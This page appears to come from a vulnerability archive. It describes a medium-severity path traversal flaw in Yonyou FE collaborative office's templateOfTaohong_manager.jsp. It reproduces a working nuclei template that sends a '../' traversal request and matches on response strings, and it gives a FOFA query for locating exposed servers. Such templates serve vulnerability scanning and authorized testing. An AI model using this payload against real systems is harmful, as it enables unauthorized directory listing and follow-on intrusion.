---
title: 'yonyou-fe-directory-traversal: FE collaborative Office templateOfTaohong_manager.jsp - Path Traversal'
cve: ''
severity: 中危
type: ''
vendor: 用友
product: yonyou fe
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-fe-directory-traversal.yaml
biupoc_url: https://poc.biu.life/ti/2bZ2MMuwSk-QMDAzv9lgzpMe3hKFW7IGTRaIKXpDnIZjVVC-orIlIcXDqXCx43He46ItWBoybkzSq-bRztks1FLURnRqlkxcGOWqgBt5tJsZ3FkV6bR6_LPDB3QrWhAT-UxS7jNm-pxEmJyRP_2P
references:
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-fe-templateOfTaohong_manager-traversal.yaml
- https://www.cnblogs.com/pursue-security/p/17684989.html
- https://s4e.io/tools/fe-collaborative-office-directory-traversal
---

# yonyou-fe-directory-traversal: FE collaborative Office templateOfTaohong_manager.jsp - Path Traversal

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2bZ2MMuwSk-QMDAzv9lgzpMe3hKFW7IGTRaIKXpDnIZjVVC-orIlIcXDqXCx43He46ItWBoybkzSq-bRztks1FLURnRqlkxcGOWqgBt5tJsZ3FkV6bR6_LPDB3QrWhAT-UxS7jNm-pxEmJyRP_2P) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：yonyou fe
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a directory traversal vulnerability in the templateOfTaohong_manager.jsp file of UFIDA FE collaborative office platform. Through the vulnerability, attackers can obtain directory files and other information, leading to further attacks.

## PoC

```yaml
id: yonyou-fe-directory-traversal

info:
  name: FE collaborative Office templateOfTaohong_manager.jsp - Path Traversal
  author: SleepingBag945
  severity: medium
  description: |
    There is a directory traversal vulnerability in the templateOfTaohong_manager.jsp file of UFIDA FE collaborative office platform. Through the vulnerability, attackers can obtain directory files and other information, leading to further attacks.
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20FE%E5%8D%8F%E4%BD%9C%E5%8A%9E%E5%85%AC%E5%B9%B3%E5%8F%B0%20templateOfTaohong_manager.jsp%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-23
  metadata:
    verified: true
    max-request: 1
    fofa-query: FE协作
  tags: yonyou,fe,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/system/mediafile/templateOfTaohong_manager.jsp?path=/../../../"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "window.location=\"templateOfTaohong_manager.jsp?path=\""
          - "var next=window.confirm(\"确定删除文件吗？\");"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502207748c375e2b85574850663ca9b42ab165cbc1bd3f85805aaa786fef1dc5c64a302210096d98640772c9fa9c3cfade6c74c4f4494c42d370141960adcc852444a1a3fb6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yonyou-fe-directory-traversal-fe-collaborative-office-templateoftaohong-manager-jsp-path-t.yaml`](../../pocs/2025/2025_yonyou-fe-directory-traversal-fe-collaborative-office-templateoftaohong-manager-jsp-path-t.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-fe-directory-traversal.yaml
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-fe-templateOfTaohong_manager-traversal.yaml
- https://www.cnblogs.com/pursue-security/p/17684989.html
- https://s4e.io/tools/fe-collaborative-office-directory-traversal
